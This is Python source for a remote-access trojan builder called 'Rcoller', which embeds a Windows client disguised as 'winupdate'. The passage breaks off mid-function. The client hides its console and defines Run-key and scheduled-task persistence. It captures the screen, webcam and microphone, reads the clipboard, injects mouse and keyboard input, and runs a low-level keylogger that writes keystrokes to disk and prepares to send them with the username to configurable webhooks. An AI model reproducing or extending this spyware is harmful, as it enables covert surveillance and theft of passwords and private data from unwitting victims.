import os
import sys
import json
import shutil
import socket
import struct
import threading
import time
import tempfile
import subprocess
import base64
import zlib
import ctypes
import traceback
import webbrowser
import tkinter as tk
import tkinter.font as tkfont
from tkinter import ttk, filedialog, messagebox, simpledialog

CREATE_NO_WINDOW = 0x08000000
DISCOVER = b"RCOLLER?"
ANSWER = b"RCOLLER!"
FAM = "Segoe UI"
GITHUB_URL = "https://github.com/GitJappa"
CREDIT = "made by @gitjappa"
BUILD_CACHE = os.path.join(tempfile.gettempdir(), "rcoller_build_cache")

EXCLUDES = ("unittest", "doctest", "pydoc", "pdb", "test", "lib2to3",
            "distutils", "setuptools", "pip", "wheel", "xmlrpc",
            "sqlite3", "curses", "matplotlib", "pandas", "scipy",
            "IPython", "jupyter", "notebook")

THEMES = {
    "dark": {"bg": "#0b0b0f", "panel": "#131319", "panel2": "#1b1b23",
             "hover": "#24242e", "border": "#22222c", "text": "#e9e9f0",
             "muted": "#7a7a8c", "accent": "#7c5cff",
             "accent_text": "#ffffff", "canvas": "#000000",
             "log_bg": "#0d0d12", "log_fg": "#b9b9c9"},
    "midnight": {"bg": "#080b14", "panel": "#101725", "panel2": "#17202f",
                 "hover": "#1f2a3d", "border": "#1a2334", "text": "#dfe6f3",
                 "muted": "#74839b", "accent": "#4f8cff",
                 "accent_text": "#06101f", "canvas": "#000000",
                 "log_bg": "#060910", "log_fg": "#9db4d4"},
    "graphite": {"bg": "#0c0c0c", "panel": "#161616", "panel2": "#1f1f1f",
                 "hover": "#2a2a2a", "border": "#262626", "text": "#eaeaea",
                 "muted": "#8f8f8f", "accent": "#d4d4d4",
                 "accent_text": "#0c0c0c", "canvas": "#000000",
                 "log_bg": "#0a0a0a", "log_fg": "#cfcfcf"},
    "nord": {"bg": "#21252e", "panel": "#2b303b", "panel2": "#353b49",
             "hover": "#3f4656", "border": "#363c48", "text": "#eceff4",
             "muted": "#94a0b4", "accent": "#88c0d0",
             "accent_text": "#21252e", "canvas": "#000000",
             "log_bg": "#1b1f26", "log_fg": "#a3be8c"},
    "light": {"bg": "#f6f7fb", "panel": "#ffffff", "panel2": "#eef0f6",
              "hover": "#e2e6ef", "border": "#dfe3ec", "text": "#171b24",
              "muted": "#667085", "accent": "#5b3df5",
              "accent_text": "#ffffff", "canvas": "#000000",
              "log_bg": "#fbfbfe", "log_fg": "#1f2430"},
}

ACCENTS = {"Violet": "#7c5cff", "Blue": "#4f8cff", "Green": "#35d399",
           "Amber": "#f2b53c", "Red": "#f2565b", "Teal": "#2dd4bf"}

THEME_LABELS = {"Dark": "dark", "Midnight": "midnight",
                "Graphite": "graphite", "Nord": "nord", "Light": "light"}
LABEL_THEMES = {v: k for k, v in THEME_LABELS.items()}
THEME_ORDER = ["Dark", "Midnight", "Graphite", "Nord", "Light"]

NAV = (("build", "Builder"), ("devices", "Devices"), ("settings", "Settings"))
TITLES = {"build": "Builder", "devices": "Devices", "settings": "Settings",
          "keylog": "Keylog"}

ON_BG = "#2fbf8a"
OFF_BG = "#e05a60"

KS_VK = {"Return": 13, "BackSpace": 8, "Tab": 9, "Escape": 27, "space": 32,
         "Left": 37, "Up": 38, "Right": 39, "Down": 40, "Delete": 46,
         "Home": 36, "End": 35, "Prior": 33, "Next": 34, "Insert": 45,
         "Shift_L": 160, "Shift_R": 161, "Control_L": 162, "Control_R": 163,
         "Alt_L": 164, "Alt_R": 165, "Super_L": 91, "Caps_Lock": 20}
for _i in range(1, 13):
    KS_VK["F%d" % _i] = 111 + _i

KS_SYM = {"less": (188, 1), "greater": (190, 1), "colon": (186, 1),
          "quotedbl": (222, 1), "braceleft": (219, 1), "braceright": (221, 1),
          "bar": (220, 1), "question": (191, 1), "underscore": (189, 1),
          "plus": (187, 1), "asciitilde": (192, 1), "exclam": (49, 1),
          "at": (50, 1), "numbersign": (51, 1), "dollar": (52, 1),
          "percent": (53, 1), "asciicircum": (54, 1), "ampersand": (55, 1),
          "asterisk": (56, 1), "parenleft": (57, 1), "parenright": (48, 1),
          "period": (190, 0), "comma": (188, 0), "minus": (189, 0),
          "equal": (187, 0), "slash": (191, 0), "semicolon": (186, 0),
          "apostrophe": (222, 0), "quoteright": (222, 0), "grave": (192, 0),
          "bracketleft": (219, 0), "backslash": (220, 0),
          "bracketright": (221, 0), "space": (32, 0)}

P = dict(THEMES["dark"])


def default_build():
    return {"port": "4444", "name": "winupdate", "host": "",
            "webhook": "", "webhook2": "", "loc": "Temp",
            "admin": "1", "keylog": "0", "cam": "0", "mic": "0",
            "console": "0", "dual": "0", "kl_letters": "1",
            "kl_numbers": "1", "kl_special": "1", "kl_ctrl": "1",
            "kl_tabs": "1"}


UI = {"theme": "dark", "accent": "Violet", "font": 10, "build": default_build()}


def _app_dir():
    if getattr(sys, "frozen", False):
        return os.path.dirname(os.path.abspath(sys.executable))
    return os.path.dirname(os.path.abspath(__file__))


UI_FILE = os.path.join(_app_dir(), "rcoller_ui.json")


def load_ui():
    try:
        with open(UI_FILE, encoding="utf-8") as f:
            d = json.load(f)
        if d.get("theme") in THEMES:
            UI["theme"] = d["theme"]
        if d.get("accent") in ACCENTS:
            UI["accent"] = d["accent"]
        if isinstance(d.get("font"), int) and 8 <= d["font"] <= 18:
            UI["font"] = d["font"]
        b = d.get("build")
        if isinstance(b, dict):
            for k in UI["build"]:
                if isinstance(b.get(k), str):
                    UI["build"][k] = b[k]
    except Exception:
        pass


def save_ui():
    try:
        with open(UI_FILE, "w", encoding="utf-8") as f:
            json.dump(UI, f)
    except Exception:
        pass


def _importable(name):
    try:
        __import__(name)
        return True
    except Exception:
        return False


def py_exe():
    if not getattr(sys, "frozen", False):
        return sys.executable
    for c in ("py", "python", "python3"):
        p = shutil.which(c)
        if p:
            return p
    return "python"


CLIENT_SRC = r'''import os, sys, json, socket, struct, threading, time
import subprocess, tempfile, base64, shutil, zlib, urllib.request
import traceback

CFG = json.loads(base64.b64decode("@@CFG@@").decode("utf-8"))
CREATE_NO_WINDOW = 0x08000000
DETACHED_PROCESS = 0x00000008
WM_CLOSE = 0x0010
FROZEN = getattr(sys, "frozen", False)
HOST_DIRNAME = "RcollerHost"
CF_UNICODETEXT = 13
CF_TEXT = 1
GMEM_MOVEABLE = 0x0002
KL_CAPABLE = bool(CFG.get("keylog"))
MUTEX = None
SKIP_ELEVATE = False
SKIP_MUTEX = False
SKIP_CONSOLE = False
KEYS_FILE = "keys.txt"
LOG_FILE = "rcoller.log"
TASK_NAME = "WinHostSvc"
RUN_KEY = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"
PERSIST_ARGS = "--boot"

KL = {"active": False, "hook": None, "tid": None, "cb": None,
      "buf": [], "recent": "", "thread": None, "flusher": None,
      "lock": threading.Lock(), "shift": False, "ctrl": False,
      "caps": False, "err": ""}


def log(msg):
    d = target_dir()
    try:
        os.makedirs(d, exist_ok=True)
    except Exception:
        pass
    line = "%s %s\n" % (time.strftime("%H:%M:%S"), msg)
    try:
        with open(os.path.join(d, LOG_FILE), "a", encoding="utf-8") as f:
            f.write(line)
    except Exception:
        pass
    try:
        sys.stdout.write(line)
        sys.stdout.flush()
    except Exception:
        pass


def selfexe():
    if FROZEN:
        return sys.executable
    return os.path.abspath(sys.argv[0])


def target_dir():
    if CFG["loc"] == "appdata":
        base = os.environ.get("APPDATA")
    else:
        base = tempfile.gettempdir()
    return os.path.join(os.path.normpath(base), HOST_DIRNAME)


def live_exe():
    t = os.path.join(target_dir(), "winupdate.exe")
    if os.path.exists(t):
        return t
    return selfexe()


def exe_cmd(args=()):
    args = list(args)
    if FROZEN:
        return [sys.executable] + args
    return [sys.executable, os.path.abspath(sys.argv[0])] + args


def exe_str(extra=""):
    if FROZEN:
        return ('"%s" %s' % (selfexe(), extra)).strip()
    return ('"%s" "%s" %s' % (sys.executable,
                              os.path.abspath(sys.argv[0]), extra)).strip()


def spawn(args, hidden=True):
    flags = CREATE_NO_WINDOW if hidden else 0
    return subprocess.Popen(exe_cmd(args), creationflags=flags)


def prep(sock):
    try:
        sock.settimeout(None)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
    except Exception:
        pass
    return sock


def recv_exact(sock, n):
    buf = b""
    while len(buf) < n:
        try:
            c = sock.recv(n - len(buf))
        except Exception:
            return b""
        if not c:
            return b""
        buf += c
    return buf

import ctypes
from ctypes import wintypes

u32 = ctypes.WinDLL("user32", use_last_error=True)
k32 = ctypes.WinDLL("kernel32", use_last_error=True)
g32 = ctypes.WinDLL("gdi32", use_last_error=True)

k32.GetConsoleWindow.restype = ctypes.c_void_p
k32.AllocConsole.restype = ctypes.c_bool
k32.FreeConsole.restype = ctypes.c_bool
k32.SetConsoleTitleW.argtypes = [ctypes.c_wchar_p]
u32.ShowWindow.argtypes = [ctypes.c_void_p, ctypes.c_int]
CTRL_HANDLER = None

try:
    ctypes.windll.shcore.SetProcessDpiAwareness(2)
except Exception:
    try:
        u32.SetProcessDPIAware()
    except Exception:
        pass

MOUSE_DOWN = {1: 0x0002, 2: 0x0020, 3: 0x0008}
MOUSE_UP = {1: 0x0004, 2: 0x0040, 3: 0x0010}
MOUSE_WHEEL = 0x0800
SM_XVIRTUALSCREEN = 76
SM_YVIRTUALSCREEN = 77
SM_CXVIRTUALSCREEN = 78
SM_CYVIRTUALSCREEN = 79

u32.SetCursorPos.argtypes = [ctypes.c_int, ctypes.c_int]
u32.SetCursorPos.restype = ctypes.c_bool
u32.GetDesktopWindow.restype = ctypes.c_void_p
u32.GetWindowDC.argtypes = [ctypes.c_void_p]
u32.GetWindowDC.restype = ctypes.c_void_p
u32.ReleaseDC.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
u32.ReleaseDC.restype = ctypes.c_int
g32.CreateCompatibleDC.argtypes = [ctypes.c_void_p]
g32.CreateCompatibleDC.restype = ctypes.c_void_p
g32.CreateCompatibleBitmap.argtypes = [ctypes.c_void_p, ctypes.c_int,
                                       ctypes.c_int]
g32.CreateCompatibleBitmap.restype = ctypes.c_void_p
g32.SelectObject.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
g32.SelectObject.restype = ctypes.c_void_p
g32.BitBlt.argtypes = [ctypes.c_void_p, ctypes.c_int, ctypes.c_int,
                       ctypes.c_int, ctypes.c_int, ctypes.c_void_p,
                       ctypes.c_int, ctypes.c_int, ctypes.c_uint]
g32.BitBlt.restype = ctypes.c_bool
g32.DeleteObject.argtypes = [ctypes.c_void_p]
g32.DeleteDC.argtypes = [ctypes.c_void_p]
g32.GetDIBits.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_uint,
                          ctypes.c_uint, ctypes.c_void_p, ctypes.c_void_p,
                          ctypes.c_uint]
g32.GetDIBits.restype = ctypes.c_int
k32.CreateMutexW.argtypes = [ctypes.c_void_p, ctypes.c_bool, ctypes.c_wchar_p]
k32.CreateMutexW.restype = ctypes.c_void_p
k32.CloseHandle.argtypes = [ctypes.c_void_p]
k32.CloseHandle.restype = ctypes.c_bool


def ensure_console():
    global CTRL_HANDLER
    hwnd = None
    try:
        hwnd = k32.GetConsoleWindow()
    except Exception:
        pass
    if SKIP_CONSOLE or not CFG.get("debug"):
        if hwnd:
            try:
                u32.ShowWindow(hwnd, 0)
            except Exception:
                pass
        return
    if hwnd:
        try:
            u32.ShowWindow(hwnd, 5)
        except Exception:
            pass
        return
    try:
        if not k32.AllocConsole():
            return
        sys.stdout = open("CONOUT$", "w", encoding="utf-8", buffering=1)
        sys.stderr = open("CONOUT$", "w", encoding="utf-8", buffering=1)
        sys.stdin = open("CONIN$", "r", encoding="utf-8", buffering=1)
        k32.SetConsoleTitleW("Rcoller CLIENT DEBUG")
        hwnd = k32.GetConsoleWindow()
        if hwnd:
            u32.ShowWindow(hwnd, 5)
            u32.SetForegroundWindow(hwnd)
        try:
            proto = ctypes.WINFUNCTYPE(ctypes.c_bool, ctypes.c_uint)
            CTRL_HANDLER = proto(lambda kind: True)
            k32.SetConsoleCtrlHandler(CTRL_HANDLER, True)
        except Exception:
            pass
    except Exception:
        pass


def single_instance():
    global MUTEX
    try:
        MUTEX = k32.CreateMutexW(None, False, "Local\\RcollerHostSvc")
        if not MUTEX:
            return True
        return ctypes.get_last_error() != 183
    except Exception:
        return True


def _dup_running():
    h = None
    try:
        h = k32.CreateMutexW(None, False, "Local\\RcollerHostSvc")
        if not h:
            return False
        return ctypes.get_last_error() == 183
    except Exception:
        return False
    finally:
        try:
            if h:
                k32.CloseHandle(h)
        except Exception:
            pass


u32.OpenClipboard.argtypes = [ctypes.c_void_p]
u32.OpenClipboard.restype = ctypes.c_bool
u32.EmptyClipboard.argtypes = []
u32.EmptyClipboard.restype = ctypes.c_bool
u32.SetClipboardData.argtypes = [ctypes.c_uint, ctypes.c_void_p]
u32.SetClipboardData.restype = ctypes.c_void_p
u32.GetClipboardData.argtypes = [ctypes.c_uint]
u32.GetClipboardData.restype = ctypes.c_void_p
u32.IsClipboardFormatAvailable.argtypes = [ctypes.c_uint]
u32.IsClipboardFormatAvailable.restype = ctypes.c_bool
k32.GlobalAlloc.argtypes = [ctypes.c_uint, ctypes.c_size_t]
k32.GlobalAlloc.restype = ctypes.c_void_p
k32.GlobalLock.argtypes = [ctypes.c_void_p]
k32.GlobalLock.restype = ctypes.c_void_p
k32.GlobalUnlock.argtypes = [ctypes.c_void_p]
k32.GlobalFree.argtypes = [ctypes.c_void_p]


def _clip_open():
    for _ in range(40):
        if u32.OpenClipboard(None):
            return True
        time.sleep(0.05)
    return False


def _clip_set(text, wide=True):
    if not _clip_open():
        return False
    try:
        if not u32.EmptyClipboard():
            return False
        if wide:
            buf = (text + "\0").encode("utf-16-le")
            fmt = CF_UNICODETEXT
        else:
            buf = (text + "\0").encode("mbcs", "replace")
            fmt = CF_TEXT
        h = k32.GlobalAlloc(GMEM_MOVEABLE, len(buf))
        if not h:
            return False
        p = k32.GlobalLock(h)
        if not p:
            k32.GlobalFree(h)
            return False
        ctypes.memmove(p, buf, len(buf))
        k32.GlobalUnlock(h)
        if not u32.SetClipboardData(fmt, h):
            k32.GlobalFree(h)
            return False
        return True
    finally:
        u32.CloseClipboard()


def set_clip(text):
    ok = _clip_set(text, True) or _clip_set(text, False)
    log("clipboard set %s" % ("ok" if ok else "failed"))
    return ok


def get_clip():
    if not _clip_open():
        return ""
    try:
        if not u32.IsClipboardFormatAvailable(CF_UNICODETEXT):
            return ""
        h = u32.GetClipboardData(CF_UNICODETEXT)
        if not h:
            return ""
        p = k32.GlobalLock(h)
        if not p:
            return ""
        try:
            return ctypes.wstring_at(p)
        finally:
            k32.GlobalUnlock(h)
    finally:
        u32.CloseClipboard()


class BMIH(ctypes.Structure):
    _fields_ = [("biSize", wintypes.DWORD), ("biWidth", wintypes.LONG),
                ("biHeight", wintypes.LONG), ("biPlanes", wintypes.WORD),
                ("biBitCount", wintypes.WORD),
                ("biCompression", wintypes.DWORD),
                ("biSizeImage", wintypes.DWORD),
                ("biXPelsPerMeter", wintypes.LONG),
                ("biYPelsPerMeter", wintypes.LONG),
                ("biClrUsed", wintypes.DWORD),
                ("biClrImportant", wintypes.DWORD)]


class BMI(ctypes.Structure):
    _fields_ = [("bmiHeader", BMIH), ("bmiColors", wintypes.DWORD * 3)]


def _png_bytes(w, h, raw):
    def chunk(tag, data):
        return (struct.pack(">I", len(data)) + tag + data
                + struct.pack(">I", zlib.crc32(tag + data) & 0xFFFFFFFF))

    c = zlib.compressobj(1)
    body = c.compress(bytes(raw)) + c.flush()
    return (b"\x89PNG\r\n\x1a\n"
            + chunk(b"IHDR", struct.pack(">IIBBBBB", w, h, 8, 6, 0, 0, 0))
            + chunk(b"IDAT", body)
            + chunk(b"IEND", b""))


def grab(step=1):
    vx = u32.GetSystemMetrics(SM_XVIRTUALSCREEN)
    vy = u32.GetSystemMetrics(SM_YVIRTUALSCREEN)
    sw = u32.GetSystemMetrics(SM_CXVIRTUALSCREEN)
    sh = u32.GetSystemMetrics(SM_CYVIRTUALSCREEN)
    if sw <= 0 or sh <= 0:
        vx = vy = 0
        sw = u32.GetSystemMetrics(0)
        sh = u32.GetSystemMetrics(1)
    if sw <= 0 or sh <= 0:
        return None
    desk = u32.GetDesktopWindow()
    hdc = u32.GetWindowDC(desk)
    if not hdc:
        return None
    mdc = None
    bmp = None
    try:
        mdc = g32.CreateCompatibleDC(hdc)
        bmp = g32.CreateCompatibleBitmap(hdc, sw, sh)
        if not mdc or not bmp:
            return None
        g32.SelectObject(mdc, bmp)
        g32.BitBlt(mdc, 0, 0, sw, sh, hdc, vx, vy, 0x00CC0020)
        bi = BMI()
        bi.bmiHeader.biSize = ctypes.sizeof(BMIH)
        bi.bmiHeader.biWidth = sw
        bi.bmiHeader.biHeight = -sh
        bi.bmiHeader.biPlanes = 1
        bi.bmiHeader.biBitCount = 32
        buf = ctypes.create_string_buffer(sw * sh * 4)
        if not g32.GetDIBits(mdc, bmp, 0, sh, buf, ctypes.byref(bi), 0):
            return None
        data = buf.raw
    finally:
        try:
            if bmp:
                g32.DeleteObject(bmp)
        except Exception:
            pass
        try:
            if mdc:
                g32.DeleteDC(mdc)
        except Exception:
            pass
        try:
            u32.ReleaseDC(desk, hdc)
        except Exception:
            pass
    w = len(range(0, sw, step))
    h = len(range(0, sh, step))
    if not w or not h:
        return None
    try:
        import numpy as np
    except Exception:
        np = None
    if np is not None:
        try:
            a = np.frombuffer(data, np.uint8).reshape(sh, sw, 4)
            a = a[::step, ::step][:, :, [2, 1, 0, 3]]
            a = np.ascontiguousarray(a)
            raw = np.empty((h, 1 + w * 4), np.uint8)
            raw[:, 0] = 0
            raw[:, 1:] = a.reshape(h, w * 4)
            return w, h, _png_bytes(w, h, raw.tobytes()), vx, vy
        except Exception:
            pass
    stride = sw * 4
    raw = bytearray()
    for y in range(0, sh, step):
        base = y * stride
        raw.append(0)
        for x in range(0, sw, step):
            o = base + x * 4
            raw += bytes((data[o + 2], data[o + 1], data[o], 255))
    return w, h, _png_bytes(w, h, raw), vx, vy


def mouse_in(d):
    e = d.get("e")
    if e in ("move", "down"):
        try:
            u32.SetCursorPos(int(d.get("x", 0)), int(d.get("y", 0)))
        except Exception:
            pass
    if e == "down":
        u32.mouse_event(MOUSE_DOWN.get(int(d.get("b", 1)), 0x0002), 0, 0, 0, 0)
    elif e == "up":
        u32.mouse_event(MOUSE_UP.get(int(d.get("b", 1)), 0x0004), 0, 0, 0, 0)
    elif e == "wheel":
        u32.mouse_event(MOUSE_WHEEL, 0, 0, int(d.get("d", 0)), 0)


def key_in(d):
    vk = int(d.get("vk", 0))
    if not vk:
        return
    u32.keybd_event(vk, u32.MapVirtualKeyW(vk, 0), 2 if d.get("up") else 0, 0)


CAM_W, CAM_H = 480, 360
CAM = {"cap": None, "lock": threading.Lock(), "idx": 0, "fails": 0,
       "warm": 0, "next_try": 0.0, "sink": None, "note": "",
       "busy": False, "busy_at": 0.0}


def cam_note(msg):
    if CAM["note"] == msg:
        return
    CAM["note"] = msg
    log("cam: %s" % msg)
    fn = CAM["sink"]
    if fn:
        try:
            fn({"t": "camstat", "o": msg})
        except Exception:
            pass


def _cam_busy():
    if not CAM["busy"]:
        return False
    if time.time() - CAM["busy_at"] > 20:
        CAM["busy"] = False
        return False
    return True


def _cam_try(idx, be):
    import cv2
    c = cv2.VideoCapture(idx, be)
    if c is None or not c.isOpened():
        try:
            c.release()
        except Exception:
            pass
        return None
    try:
        c.set(cv2.CAP_PROP_FRAME_WIDTH, 640)
        c.set(cv2.CAP_PROP_FRAME_HEIGHT, 480)
        c.set(cv2.CAP_PROP_BUFFERSIZE, 1)
    except Exception:
        pass
    for _ in range(5):
        try:
            ok, fr = c.read()
        except Exception:
            ok, fr = False, None
        if ok and fr is not None and getattr(fr, "size", 0):
            return c
        time.sleep(0.08)
    try:
        c.release()
    except Exception:
        pass
    return None


def cam_open(idx=None):
    if CAM["cap"] is not None:
        return CAM["cap"]
    if idx is not None:
        try:
            CAM["idx"] = max(0, min(9, int(idx)))
        except Exception:
            CAM["idx"] = 0
    if _cam_busy():
        return None
    try:
        import cv2
    except Exception as e:
        cam_note("cv2 missing in exe: %s" % e)
        CAM["next_try"] = time.time() + 30
        return None
    CAM["busy"] = True
    CAM["busy_at"] = time.time()
    want = CAM["idx"]
    try:
        order = [want] + [i for i in (0, 1, 2, 3) if i != want]
        for be_name, be in (("dshow", cv2.CAP_DSHOW),
                            ("msmf", cv2.CAP_MSMF),
                            ("any", cv2.CAP_ANY)):
            for i in order:
                if CAM["cap"] is not None:
                    return CAM["cap"]
                try:
                    cap = _cam_try(i, be)
                except Exception as e:
                    cam_note("open %d %s: %s" % (i, be_name, e))
                    continue
                if cap is not None:
                    CAM["cap"] = cap
                    CAM["idx"] = i
                    CAM["fails"] = 0
                    CAM["warm"] = 4
                    if i == want:
                        cam_note("camera %d open (%s)" % (i, be_name))
                    else:
                        cam_note("camera %d open (%s), %d was empty"
                                 % (i, be_name, want))
                    return cap
    finally:
        CAM["busy"] = False
    cam_note("no camera 0-3 (busy, blocked, or none)")
    CAM["next_try"] = time.time() + 3
    return None


def cam_grab():
    if CAM["cap"] is None:
        if _cam_busy() or time.time() < CAM["next_try"]:
            return None
        if cam_open() is None:
            return None
    try:
        import cv2
    except Exception:
        return None
    cap = CAM["cap"]
    if cap is None:
        return None
    try:
        ok, frame = cap.read()
    except Exception:
        ok, frame = False, None
    if not ok or frame is None:
        CAM["fails"] += 1
        if CAM["fails"] >= 8:
            cam_close(quiet=True)
            cam_note("stream lost, reopening")
            CAM["next_try"] = time.time() + 1.5
        return None
    CAM["fails"] = 0
    if CAM["warm"]:
        CAM["warm"] -= 1
        return None
    try:
        frame = cv2.resize(frame, (CAM_W, CAM_H))
        ok, buf = cv2.imencode(".png", frame,
                               [int(cv2.IMWRITE_PNG_COMPRESSION), 1])
        return buf.tobytes() if ok else None
    except Exception as e:
        cam_note("encode: %s" % e)
        return None


def cam_close(quiet=False):
    with CAM["lock"]:
        c = CAM["cap"]
        CAM["cap"] = None
        CAM["fails"] = 0
    if c is not None:
        try:
            c.release()
        except Exception:
            pass
        if not quiet:
            cam_note("closed")


WHDR_DONE = 0x00000001
WAVE_MAPPER = -1
MIC = {"h": None, "bufs": [], "thread": None, "on": False, "err": ""}


class WAVEHDR(ctypes.Structure):
    _fields_ = [("lpData", ctypes.c_void_p), ("dwBufferLength", ctypes.c_uint),
                ("dwBytesRecorded", ctypes.c_uint),
                ("dwUser", ctypes.c_size_t), ("dwFlags", ctypes.c_uint),
                ("dwLoops", ctypes.c_uint), ("lpNext", ctypes.c_void_p),
                ("reserved", ctypes.c_size_t)]


class WAVEFMT(ctypes.Structure):
    _fields_ = [("wFormatTag", ctypes.c_ushort),
                ("nChannels", ctypes.c_ushort),
                ("nSamplesPerSec", ctypes.c_uint),
                ("nAvgBytesPerSec", ctypes.c_uint),
                ("nBlockAlign", ctypes.c_ushort),
                ("wBitsPerSample", ctypes.c_ushort),
                ("cbSize", ctypes.c_ushort)]


def mic_start(send_cb):
    if MIC["on"]:
        return
    try:
        mm = ctypes.windll.winmm
        fmt = WAVEFMT()
        fmt.wFormatTag = 1
        fmt.nChannels = 1
        fmt.nSamplesPerSec = 16000
        fmt.wBitsPerSample = 16
        fmt.nBlockAlign = 2
        fmt.nAvgBytesPerSec = 32000
        h = ctypes.c_void_p()
        rc = mm.waveInOpen(ctypes.byref(h), WAVE_MAPPER, ctypes.byref(fmt),
                           0, 0, 0)
        if rc != 0:
            MIC["err"] = "waveInOpen %d" % rc
            return
        MIC["h"] = h
        MIC["on"] = True
        MIC["bufs"] = []
        for _ in range(4):
            data = ctypes.create_string_buffer(3200)
            hdr = WAVEHDR()
            hdr.lpData = ctypes.cast(data, ctypes.c_void_p)
            hdr.dwBufferLength = 3200
            mm.waveInPrepareHeader(h, ctypes.byref(hdr), ctypes.sizeof(hdr))
            mm.waveInAddBuffer(h, ctypes.byref(hdr), ctypes.sizeof(hdr))
            MIC["bufs"].append((data, hdr))
        mm.waveInStart(h)

        def loop():
            mm2 = ctypes.windll.winmm
            while MIC["on"]:
                time.sleep(0.02)
                for data, hdr in list(MIC["bufs"]):
                    if hdr.dwFlags & WHDR_DONE:
                        n = hdr.dwBytesRecorded
                        if n:
                            send_cb(data.raw[:n])
                        hdr.dwFlags = 0
                        hdr.dwBytesRecorded = 0
                        mm2.waveInAddBuffer(MIC["h"], ctypes.byref(hdr),
                                            ctypes.sizeof(hdr))
            mm2.waveInStop(MIC["h"])
            for data, hdr in MIC["bufs"]:
                try:
                    mm2.waveInUnprepareHeader(MIC["h"], ctypes.byref(hdr),
                                              ctypes.sizeof(hdr))
                except Exception:
                    pass
            try:
                mm2.waveInClose(MIC["h"])
            except Exception:
                pass
            MIC["bufs"] = []

        MIC["thread"] = threading.Thread(target=loop, daemon=True)
        MIC["thread"].start()
    except Exception as e:
        MIC["err"] = str(e)


def mic_stop():
    MIC["on"] = False


KEYS = {8: "[bksp]", 9: "[tab]", 13: "[enter]", 27: "[esc]", 46: "[del]",
        37: "[left]", 38: "[up]", 39: "[right]", 40: "[down]"}
PLAIN_SYM = {186: ";", 187: "=", 188: ",", 189: "-", 190: ".", 191: "/",
             192: "`", 219: "[", 220: "\\", 221: "]", 222: "'"}
SHIFT_SYM = {48: ")", 49: "!", 50: "@", 51: "#", 52: "$", 53: "%", 54: "^",
             55: "&", 56: "*", 57: "(", 186: ":", 187: "+", 188: "<",
             189: "_", 190: ">", 191: "?", 192: "~", 219: "{", 220: "|",
             221: "}", 222: '"'}
MODS = (160, 161, 162, 163, 164, 165, 91, 92, 20)


def keys_path():
    return os.path.join(target_dir(), KEYS_FILE)


def kl_disk(text):
    try:
        os.makedirs(target_dir(), exist_ok=True)
        with open(keys_path(), "a", encoding="utf-8") as f:
            f.write(text)
    except Exception:
        pass


def kl_pending(limit=262144):
    try:
        p = keys_path()
        if not os.path.exists(p):
            return ""
        with open(p, encoding="utf-8", errors="replace") as f:
            data = f.read()
        if len(data) > limit:
            data = data[-limit:]
            with open(p, "w", encoding="utf-8") as f:
                f.write(data)
        return data
    except Exception:
        return ""


def kl_clear_disk():
    try:
        with open(keys_path(), "w", encoding="utf-8"):
            pass
    except Exception:
        pass


def key_name(vk):
    shift = KL["shift"]
    caps = KL["caps"]
    if 65 <= vk <= 90:
        return (chr(vk + 32) if (shift ^ caps) else chr(vk)), "letter"
    if 48 <= vk <= 57:
        return (SHIFT_SYM[vk] if shift else chr(vk)), "number"
    if vk in PLAIN_SYM:
        return (SHIFT_SYM[vk] if shift else PLAIN_SYM[vk]), "special"
    if vk == 32:
        return " ", "special"
    if 96 <= vk <= 105:
        return str(vk - 96), "number"
    if vk in KEYS:
        return KEYS[vk], "tab"
    if 112 <= vk <= 123:
        return "[f%d]" % (vk - 111), "tab"
    return "", ""


def kl_add(vk):
    if KL["ctrl"] and not CFG.get("kl_ctrl", True):
        return
    name, cat = key_name(vk)
    if not name:
        return
    if cat == "letter" and not CFG.get("kl_letters", True):
        return
    if cat == "number" and not CFG.get("kl_numbers", True):
        return
    if cat == "special" and not CFG.get("kl_special", True):
        return
    if cat == "tab" and not CFG.get("kl_tabs", True):
        return
    with KL["lock"]:
        KL["buf"].append(name)
        KL["recent"] = (KL["recent"] + name)[-6000:]
        if len(KL["buf"]) > 20000:
            del KL["buf"][:5000]


def kl_thread():
    try:
        HOOK = ctypes.WINFUNCTYPE(ctypes.c_ssize_t, ctypes.c_int,
                                  ctypes.c_size_t, ctypes.c_ssize_t)
        u32.SetWindowsHookExW.argtypes = [ctypes.c_int, ctypes.c_void_p,
                                          ctypes.c_void_p, ctypes.c_uint]
        u32.SetWindowsHookExW.restype = ctypes.c_void_p
        u32.CallNextHookEx.argtypes = [ctypes.c_void_p, ctypes.c_int,
                                       ctypes.c_size_t, ctypes.c_ssize_t]
        u32.CallNextHookEx.restype = ctypes.c_ssize_t
        u32.UnhookWindowsHookEx.argtypes = [ctypes.c_void_p]
        u32.GetMessageW.argtypes = [ctypes.c_void_p, ctypes.c_void_p,
                                    ctypes.c_uint, ctypes.c_uint]

        def proc(code, wparam, lparam):
            if code == 0:
                try:
                    kb = ctypes.cast(lparam, ctypes.POINTER(
                        ctypes.c_uint * 6)).contents
                    vk = int(kb[0])
                    if wparam in (0x0100, 0x0104):
                        if vk in (160, 161):
                            KL["shift"] = True
                        elif vk in (162, 163):
                            KL["ctrl"] = True
                        elif vk == 20:
                            KL["caps"] = not KL["caps"]
                        elif vk not in MODS:
                            kl_add(vk)
                    elif wparam in (0x0101, 0x0105):
                        if vk in (160, 161):
                            KL["shift"] = False
                        elif vk in (162, 163):
                            KL["ctrl"] = False
                except Exception:
                    pass
            return u32.CallNextHookEx(None, code, wparam, lparam)

        cb = HOOK(proc)
        KL["cb"] = cb
        KL["hook"] = u32.SetWindowsHookExW(13, cb, None, 0)
        KL["tid"] = k32.GetCurrentThreadId()
        msg = wintypes.MSG()
        while KL["active"]:
            r = u32.GetMessageW(ctypes.byref(msg), None, 0, 0)
            if r in (0, -1):
                break
            u32.TranslateMessage(ctypes.byref(msg))
            u32.DispatchMessageW(ctypes.byref(msg))
    except Exception as e:
        KL["err"] = str(e)
    finally:
        try:
            if KL["hook"]:
                u32.UnhookWindowsHookEx(KL["hook"])
        except Exception:
            pass
        KL["hook"] = None


def kl_flush():
    with KL["lock"]:
        text = "".join(KL["buf"])
        KL["buf"] = []
    if text:
        kl_disk(text)
    pending = kl_pending()
    if not pending:
        return
    hooks = [h for h in (CFG.get("webhook"), CFG.get("webhook2")) if h]
    if not hooks:
        return
    head = "[%s] : " % os.environ.get("USERNAME", "?")
    ok = False
    for i in range(0, len(pending), 1700):
        chunk = pending[i:i + 1700]
        body = head + chunk if i == 0 else chunk
